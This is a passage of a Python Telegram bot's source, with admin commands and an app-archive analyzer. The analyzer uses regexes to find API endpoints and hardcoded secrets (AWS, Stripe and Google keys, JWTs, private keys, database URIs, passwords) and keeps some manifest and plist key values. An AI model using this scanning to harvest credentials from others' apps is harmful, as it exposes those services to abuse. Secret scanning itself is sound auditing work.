            await update.effective_message.reply_text(f"✅ Global → `{num}`", parse_mode='Markdown')
        elif target in db["users"]:
            db["users"][target]["daily_limit"] = None if num==0 else num
            _save_db_sync(db)
            await update.effective_message.reply_text(f"✅ `{target}` → `{num}`", parse_mode='Markdown')
        else:
            await update.effective_message.reply_text(f"❌ မတွေ့ပါ", parse_mode='Markdown')

@admin_only
async def cmd_userinfo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/userinfo <id>`", parse_mode='Markdown')
    target = context.args[0]
    async with db_lock:
        db = _load_db_sync()
    if target not in db["users"]:
        return await update.effective_message.reply_text(f"❌ `{target}` မတွေ့ပါ", parse_mode='Markdown')
    u   = db["users"][target]
    lim = u.get("daily_limit") or db["settings"]["global_daily_limit"]
    recent = "\n".join(
        f"  {'✅' if d['status']=='success' else '❌'} `{d['url'][:40]}` {d['time']}"
        for d in reversed(u.get("downloads",[])[-5:])
    ) or "  (none)"
    await update.effective_message.reply_text(
        f"👤 *{u['name']}* (`{target}`)\n"
        f"🚫 Banned: {'Yes' if u['banned'] else 'No'}\n"
        f"📅 Limit: `{lim}` | Today: `{u['count_today']}`\n"
        f"📦 Total: `{u['total_downloads']}`\n\nRecent:\n{recent}",
        parse_mode='Markdown'
    )

@admin_only
async def cmd_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/broadcast <msg>`", parse_mode='Markdown')
    text = ' '.join(context.args)
    async with db_lock:
        db = _load_db_sync()
    sent = failed = skipped = 0
    status_msg = await update.effective_message.reply_text("📢 Broadcasting... 0 sent")
    for idx, uid_str in enumerate(db["users"]):
        try:
            await context.bot.send_message(int(uid_str), f"📢 *Admin*\n\n{text}", parse_mode='Markdown')
            sent += 1
            await asyncio.sleep(0.05)          # 20 msgs/sec ကို မကျော်ဖို့
        except RetryAfter as e:
            wait = e.retry_after + 2
            logger.warning("Broadcast RetryAfter: sleeping %ds", wait)
            await asyncio.sleep(wait)
            try:                               # retry once after flood wait
                await context.bot.send_message(int(uid_str), f"📢 *Admin*\n\n{text}", parse_mode='Markdown')
                sent += 1
            except Exception:
                failed += 1
        except Exception:
            failed += 1
        if (idx + 1) % 10 == 0:              # progress every 10 users
            try:
                await status_msg.edit_text(f"📢 Broadcasting... `{sent}` sent | `{failed}` failed")
            except Exception:
                pass
    await status_msg.edit_text(f"✅ Broadcast ပြီးပါပြီ\n✉️ Sent: `{sent}` | ❌ Failed: `{failed}`", parse_mode='Markdown')

@admin_only
async def cmd_allusers(update: Update, context: ContextTypes.DEFAULT_TYPE):
    async with db_lock:
        db = _load_db_sync()
    if not db["users"]: return await update.effective_message.reply_text("Empty")
    lines = ["👥 *Users*\n"]
    for uid, u in list(db["users"].items())[:30]:
        icon = "🚫" if u["banned"] else "✅"
        lines.append(f"{icon} `{uid}` — {u['name']} | {u['total_downloads']} DL")
    await update.effective_message.reply_text("\n".join(lines), parse_mode='Markdown')

@admin_only
async def cmd_setpages(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/setpages 50`")
    async with db_lock:
        db = _load_db_sync()
        db["settings"]["max_pages"] = int(context.args[0])
        _save_db_sync(db)
    await update.effective_message.reply_text(f"✅ Max pages → `{context.args[0]}`", parse_mode='Markdown')

@admin_only
async def cmd_setassets(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args: return await update.effective_message.reply_text("Usage: `/setassets 500`")
    async with db_lock:
        db = _load_db_sync()
        db["settings"]["max_assets"] = int(context.args[0])
        _save_db_sync(db)
    await update.effective_message.reply_text(f"✅ Max assets → `{context.args[0]}`", parse_mode='Markdown')



# ══════════════════════════════════════════════════
# 📱  APP / APK / IPA / ZIP ANALYZER
# ══════════════════════════════════════════════════

# Supported file types
_APP_EXTS = {
    '.apk':  'Android APK',
    '.xapk': 'Android XAPK',
    '.aab':  'Android App Bundle',
    '.ipa':  'iOS IPA',
    '.jar':  'Java JAR',
    '.war':  'Java WAR',
    '.zip':  'ZIP Archive',
    '.aar':  'Android Library',
}

# ── Regex patterns for API/URL/Key extraction ────
_APP_URL_PATTERNS = [
    # Full URLs
    re.compile(r'https?://[^\s\'"<>{}\[\]\\|^`]{8,200}'),
    # API paths
    re.compile(r'[\'"/]((?:api|rest|graphql|v\d+)/[^\s\'"<>]{3,120})[\'"/]'),
    # Base URLs
    re.compile(r'(?:BASE_URL|baseUrl|base_url|API_URL|apiUrl|HOST|ENDPOINT)\s*[=:]\s*[\'"]([^\'"]{8,150})[\'"]', re.I),
    # WebSocket
    re.compile(r'wss?://[^\s\'"<>{}\[\]\\]{8,150}'),
]

_APP_SECRET_PATTERNS = {
    'API Key':        re.compile(r'(?:api[_-]?key|apikey)\s*[=:]\s*[\'"]([A-Za-z0-9_\-]{16,80})[\'"]', re.I),
    'Secret Key':     re.compile(r'(?:secret[_-]?key|client_secret)\s*[=:]\s*[\'"]([A-Za-z0-9_\-]{16,80})[\'"]', re.I),
    'Bearer Token':   re.compile(r'[Bb]earer\s+([A-Za-z0-9\-_\.]{20,200})'),
    'AWS Key':        re.compile(r'AKIA[0-9A-Z]{16}'),
    'AWS Secret':     re.compile(r'(?:aws_secret|AWS_SECRET)[^\'"]{0,10}[\'"]([A-Za-z0-9/+=]{40})[\'"]', re.I),
    'Google API':     re.compile(r'AIza[0-9A-Za-z\-_]{35}'),
    'Firebase URL':   re.compile(r'https://[a-z0-9\-]+\.firebaseio\.com'),
    'Firebase Key':   re.compile(r'[\'"]([A-Za-z0-9_\-]{39}):APA91b[A-Za-z0-9_\-]{134}[\'"]'),
    'Stripe Key':     re.compile(r'(?:sk|pk)_(?:live|test)_[A-Za-z0-9]{24,}'),
    'Twilio SID':     re.compile(r'AC[0-9a-fA-F]{32}'),
    'Private Key':    re.compile(r'-----BEGIN (?:RSA |EC )?PRIVATE KEY-----'),
    'JWT Token':      re.compile(r'eyJ[A-Za-z0-9\-_]{10,}\.[A-Za-z0-9\-_]{10,}\.[A-Za-z0-9\-_]{10,}'),
    'MongoDB URI':    re.compile(r'mongodb(?:\+srv)?://[^\s\'"<>]{10,150}'),
    'MySQL URI':      re.compile(r'mysql://[^\s\'"<>]{10,150}'),
    'Postgres URI':   re.compile(r'postgres(?:ql)?://[^\s\'"<>]{10,150}'),
    'Hardcoded Pass': re.compile(r'(?:password|passwd|pwd)\s*[=:]\s*[\'"]([^\'"]{6,60})[\'"]', re.I),
}

# ── File types to scan inside archive ───────────
_SCAN_EXTENSIONS = {
    '.smali', '.java', '.kt', '.xml', '.json', '.yaml', '.yml',
    '.properties', '.gradle', '.plist', '.js', '.ts', '.html',
    '.txt', '.cfg', '.conf', '.env', '.config', '.swift',
    '.m', '.h', '.cpp', '.py', '.rb', '.php', '.go', '.rs',
    '.dart', '.cs', '.strings', '.ini',
}

_BINARY_EXTS = {'.dex', '.so', '.dylib', '.dll', '.class'}

# Files/dirs to skip (build artifacts, noise)
_SKIP_DIRS = {
    'res/drawable', 'res/mipmap', 'res/raw', 'res/anim',
    '__MACOSX', 'META-INF', 'kotlin', 'okhttp3', 'retrofit2',
    'com/google/android', 'com/facebook', 'com/squareup',
    'io/fabric', 'com/crashlytics', 'com/amplitude',
}


def _should_skip(filepath: str) -> bool:
    fp = filepath.replace('\\', '/')
    return any(skip in fp for skip in _SKIP_DIRS)


def _scan_text_content(text: str, source_file: str) -> dict:
    """Text/source file တစ်ခုထဲမှာ URLs, APIs, secrets ရှာ"""
    urls    = set()
    secrets = {}

    for pat in _APP_URL_PATTERNS:
        for m in pat.findall(text):
            url = m.strip().rstrip('.,;\'"\\/)')
            if len(url) > 8 and not any(noise in url for noise in [
                'schemas.android', 'xmlns', 'w3.org', 'apache.org',
                'example.com', 'localhost', 'schema.org',
            ]):
                urls.add(url)

    for name, pat in _APP_SECRET_PATTERNS.items():
        matches = pat.findall(text)
        if matches:
            # Don't store full secrets — just flag existence
            secrets[name] = len(matches)

    return {"urls": list(urls), "secrets": secrets, "file": source_file}


def _extract_strings_from_binary(data: bytes) -> list:
    """Binary (DEX/SO) ထဲမှာ printable strings ရှာ"""
    strings = []
    current = []
    for byte in data:
        ch = chr(byte)
        if ch.isprintable() and byte not in (0,):
            current.append(ch)
        else:
            if len(current) >= 6:
                s = ''.join(current)
                # Only keep if looks like URL or API path
                if ('http' in s or '/api/' in s or '.com' in s
                        or '.json' in s or 'firebase' in s.lower()):
                    strings.append(s)
            current = []
    return strings[:500]  # cap


def _parse_android_manifest(xml_text: str) -> dict:
    """AndroidManifest.xml ထဲမှာ package, permissions, activities ရှာ"""
    info = {"package": "", "permissions": [], "activities": [],
            "services": [], "receivers": [], "meta_data": {}}
    try:
        # package name
        m = re.search(r'package=[\'"]([^\'"]+)[\'"]', xml_text)
        if m: info["package"] = m.group(1)

        # permissions
        for m in re.finditer(r'uses-permission[^>]+android:name=[\'"]([^\'"]+)[\'"]', xml_text):
            info["permissions"].append(m.group(1).replace('android.permission.', ''))

        # activities
        for m in re.finditer(r'activity[^>]+android:name=[\'"]([^\'"]+)[\'"]', xml_text):
            info["activities"].append(m.group(1))

        # services
        for m in re.finditer(r'service[^>]+android:name=[\'"]([^\'"]+)[\'"]', xml_text):
            info["services"].append(m.group(1))

        # meta-data (API keys often here)
        for m in re.finditer(r'meta-data[^>]+android:name=[\'"]([^\'"]+)[\'"][^>]+android:value=[\'"]([^\'"]+)[\'"]', xml_text):
            info["meta_data"][m.group(1)] = m.group(2)[:80]

    except Exception:
        pass
    return info


def _parse_ios_info_plist(plist_text: str) -> dict:
    """iOS Info.plist ထဲမှာ bundle ID, keys ရှာ"""
    info = {"bundle_id": "", "permissions": [], "url_schemes": [], "keys": {}}
    try:
        m = re.search(r'<key>CFBundleIdentifier</key>\s*<string>([^<]+)</string>', plist_text)
        if m: info["bundle_id"] = m.group(1)

        # URL Schemes
        for m in re.finditer(r'CFBundleURLSchemes.*?<string>([^<]+)</string>', plist_text, re.S):
            info["url_schemes"].append(m.group(1))

        # Privacy usage descriptions (permissions)
        for m in re.finditer(r'<key>(NS\w+UsageDescription)</key>\s*<string>([^<]{0,80})</string>', plist_text):
            info["permissions"].append(m.group(1))

        # API-related keys
        api_keys = ['GoogleService', 'Firebase', 'FacebookAppID', 'API', 'Key', 'Secret', 'Token']
        for m in re.finditer(r'<key>([^<]+)</key>\s*<string>([^<]{4,80})</string>', plist_text):
            k, v = m.group(1), m.group(2)
            if any(ak.lower() in k.lower() for ak in api_keys):
                info["keys"][k] = v[:60]

    except Exception:
        pass
    return info


def analyze_app_file(filepath: str, progress_cb=None) -> dict:
    """
    APK/IPA/ZIP/JAR ကို analyze လုပ်ပြီး:
    - API endpoints
    - Hardcoded secrets/keys
    - AndroidManifest / Info.plist info
    - Network URLs
    - Source file list
    ထုတ်ပေး
    """
    result = {
        "file_type":   "",
        "file_size_mb": 0,
        "app_info":    {},
        "urls":        [],
        "api_paths":   [],
        "secrets":     {},
        "source_files": [],
        "binary_urls": [],
        "stats":       {},
        "errors":      [],
    }

    try:
        ext      = os.path.splitext(filepath)[1].lower()
        fsize_mb = os.path.getsize(filepath) / 1024 / 1024
        result["file_type"]    = _APP_EXTS.get(ext, ext.upper())
        result["file_size_mb"] = round(fsize_mb, 2)

        if not zipfile.is_zipfile(filepath):
            result["errors"].append("Not a valid ZIP/APK/IPA file")
            return result

        all_urls    = set()
        all_secrets = {}   # {name: count}
        source_files = []

        with zipfile.ZipFile(filepath, 'r') as zf:
            names = zf.namelist()
            result["stats"]["total_files"] = len(names)
            if progress_cb:
                progress_cb(f"📂 Files: `{len(names)}`  Extracting...")

            text_count = 0
            for i, name in enumerate(names):
                if _should_skip(name):
                    continue

                _, fext = os.path.splitext(name.lower())

                # ── Text files: scan directly ──────────
                if fext in _SCAN_EXTENSIONS:
                    try:
                        data = zf.read(name)
                        text = data.decode('utf-8', errors='replace')
                        scan = _scan_text_content(text, name)

                        for url in scan["urls"]:
                            all_urls.add(url)
                        for sec_name, cnt in scan["secrets"].items():
                            all_secrets[sec_name] = all_secrets.get(sec_name, 0) + cnt

                        if scan["urls"] or scan["secrets"]:
                            source_files.append({
                                "file":    name,
                                "urls":    len(scan["urls"]),
                                "secrets": list(scan["secrets"].keys()),
                            })

                        # AndroidManifest.xml
                        if name == 'AndroidManifest.xml' and '<manifest' in text:
                            result["app_info"] = _parse_android_manifest(text)
                            result["app_info"]["platform"] = "Android"

                        # iOS Info.plist
                        if name.endswith('Info.plist') and 'CFBundle' in text:
                            result["app_info"] = _parse_ios_info_plist(text)
                            result["app_info"]["platform"] = "iOS"

                        text_count += 1
                    except Exception as e:
                        result["errors"].append(f"{name}: {e}")

                # ── Binary files: string extraction ────
                elif fext in _BINARY_EXTS and fsize_mb < 20:
                    try:
                        data = zf.read(name)
                        bin_strings = _extract_strings_from_binary(data)
                        for s in bin_strings:
                            all_urls.add(s)
                    except Exception:
                        pass

                if progress_cb and (i + 1) % 50 == 0:
                    progress_cb(
                        f"🔍 Scanning `{i+1}/{len(names)}`\n"
                        f"🌐 URLs: `{len(all_urls)}` | 🔑 Secrets: `{len(all_secrets)}`"
                    )

        # ── Categorize URLs ───────────────────────────
        api_paths = set()
        full_urls = set()
        ws_urls   = set()

        for u in all_urls:
            u = u.strip().rstrip('/.,;')
            if not u: continue
            if u.startswith('wss://') or u.startswith('ws://'):
                ws_urls.add(u)
            elif u.startswith('http'):
                full_urls.add(u)
                # Extract path as API path too
                try:
                    p = urlparse(u).path
                    if p and len(p) > 3 and any(k in p for k in [
                        '/api/', '/rest/', '/v1/', '/v2/', '/graphql', '/auth', '/user'
                    ]):
                        api_paths.add(p)
                except Exception:
                    pass
            elif u.startswith('/'):
                api_paths.add(u)

        result["urls"]         = sorted(full_urls)[:300]
        result["api_paths"]    = sorted(api_paths)[:200]
        result["ws_urls"]      = sorted(ws_urls)[:50]
        result["secrets"]      = all_secrets
        result["source_files"] = sorted(source_files,
                                         key=lambda x: x["urls"] + len(x["secrets"]) * 3,
                                         reverse=True)[:30]
        result["stats"].update({
            "text_files_scanned": text_count,
            "unique_urls":        len(full_urls),
            "api_paths":          len(api_paths),
            "ws_urls":            len(ws_urls),
            "secret_types":       len(all_secrets),
        })

    except Exception as e:
        result["errors"].append(str(e))

    return result



# ── Admin callbacks ───────────────────────────────

async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.from_user.id not in ADMIN_IDS:
        await query.answer("🚫 Admin only", show_alert=True); return
    if update.effective_chat.type != "private":
        await query.answer("Private chat only", show_alert=True); return

    async with db_lock:
        db = _load_db_sync()
    data = query.data

    if data == "adm_users":
        lines = ["👥 *Users*\n"]
        for uid, u in list(db["users"].items())[:20]:
            icon = "🚫" if u["banned"] else "✅"
            lines.append(f"{icon} `{uid}` — {u['name']} | {u['total_downloads']} DL")
        kb = [[InlineKeyboardButton("🔙 Back", callback_data="adm_back")]]
        try: await query.edit_message_text("\n".join(lines) or "Empty", reply_markup=InlineKeyboardMarkup(kb), parse_mode='Markdown')
        except BadRequest: pass

    elif data == "adm_stats":
        today   = str(date.today())
        tdl     = sum(u.get("total_downloads",0) for u in db["users"].values())
        tdl_day = sum(u["count_today"] for u in db["users"].values() if u.get("last_date")==today)
        top = sorted(db["users"].items(), key=lambda x: x[1].get("total_downloads",0), reverse=True)[:5]
        top_txt = "\n".join(f"  {i+1}. {u['name']} ({u['total_downloads']})" for i,(_,u) in enumerate(top)) or "None"
        kb = [[InlineKeyboardButton("🔙 Back", callback_data="adm_back")]]
        await query.edit_message_text(
            f"📊 *Stats*\n\nTotal: `{tdl}` | Today: `{tdl_day}`\n\n🏆 Top:\n{top_txt}",
            reply_markup=InlineKeyboardMarkup(kb), parse_mode='Markdown'
        )

    elif data == "adm_settings":
        s  = db["settings"]
        kb = [[InlineKeyboardButton("🔙 Back", callback_data="adm_back")]]
        await query.edit_message_text(
            f"⚙️ *Settings*\n\n"
            f"Daily Limit: `{s['global_daily_limit']}` (`/setlimit global <n>`)\n"
            f"Max Pages: `{s['max_pages']}` (`/setpages <n>`)\n"
            f"Max Assets: `{s['max_assets']}` (`/setassets <n>`)\n"
            f"Bot: `{'ON' if s['bot_enabled'] else 'OFF'}`\n"
            f"Rate Limit: `{RATE_LIMIT_SEC}s` per request\n"
            f"Max Asset Size: `{MAX_ASSET_MB}MB`\n"
            f"Split: `{SPLIT_MB}MB`",
            reply_markup=InlineKeyboardMarkup(kb), parse_mode='Markdown'
        )

    elif data == "adm_toggle_bot":
        async with db_lock:
            db2 = _load_db_sync()
            db2["settings"]["bot_enabled"] = not db2["settings"]["bot_enabled"]
            _save_db_sync(db2)
            new_state = db2["settings"]["bot_enabled"]
        await query.answer(f"Bot is now {'🟢 ON' if new_state else '🔴 OFF'}", show_alert=True)
        async with db_lock:
            db3 = _load_db_sync()
        await _send_admin_panel(query, db3)

    elif data == "adm_log":
        all_logs = []
        for uid, u in db["users"].items():
            for d in u.get("downloads",[]): all_logs.append((u["name"], d))
        all_logs.sort(key=lambda x: x[1]["time"], reverse=True)
        lines = ["📜 *Recent 15*\n"]
        for name, d in all_logs[:15]:
            icon = "✅" if d["status"]=="success" else "❌"
            lines.append(f"{icon} *{name}* `{d['url'][:35]}` {d['time']}")
        kb = [[InlineKeyboardButton("🔙 Back", callback_data="adm_back")]]
        await query.edit_message_text(
            "\n".join(lines) if len(lines)>1 else "Empty",
            reply_markup=InlineKeyboardMarkup(kb), parse_mode='Markdown'
        )

    elif data == "adm_back":
        await _send_admin_panel(query, db)


# ══════════════════════════════════════════════════
# 🚀  MAIN
# ══════════════════════════════════════════════════

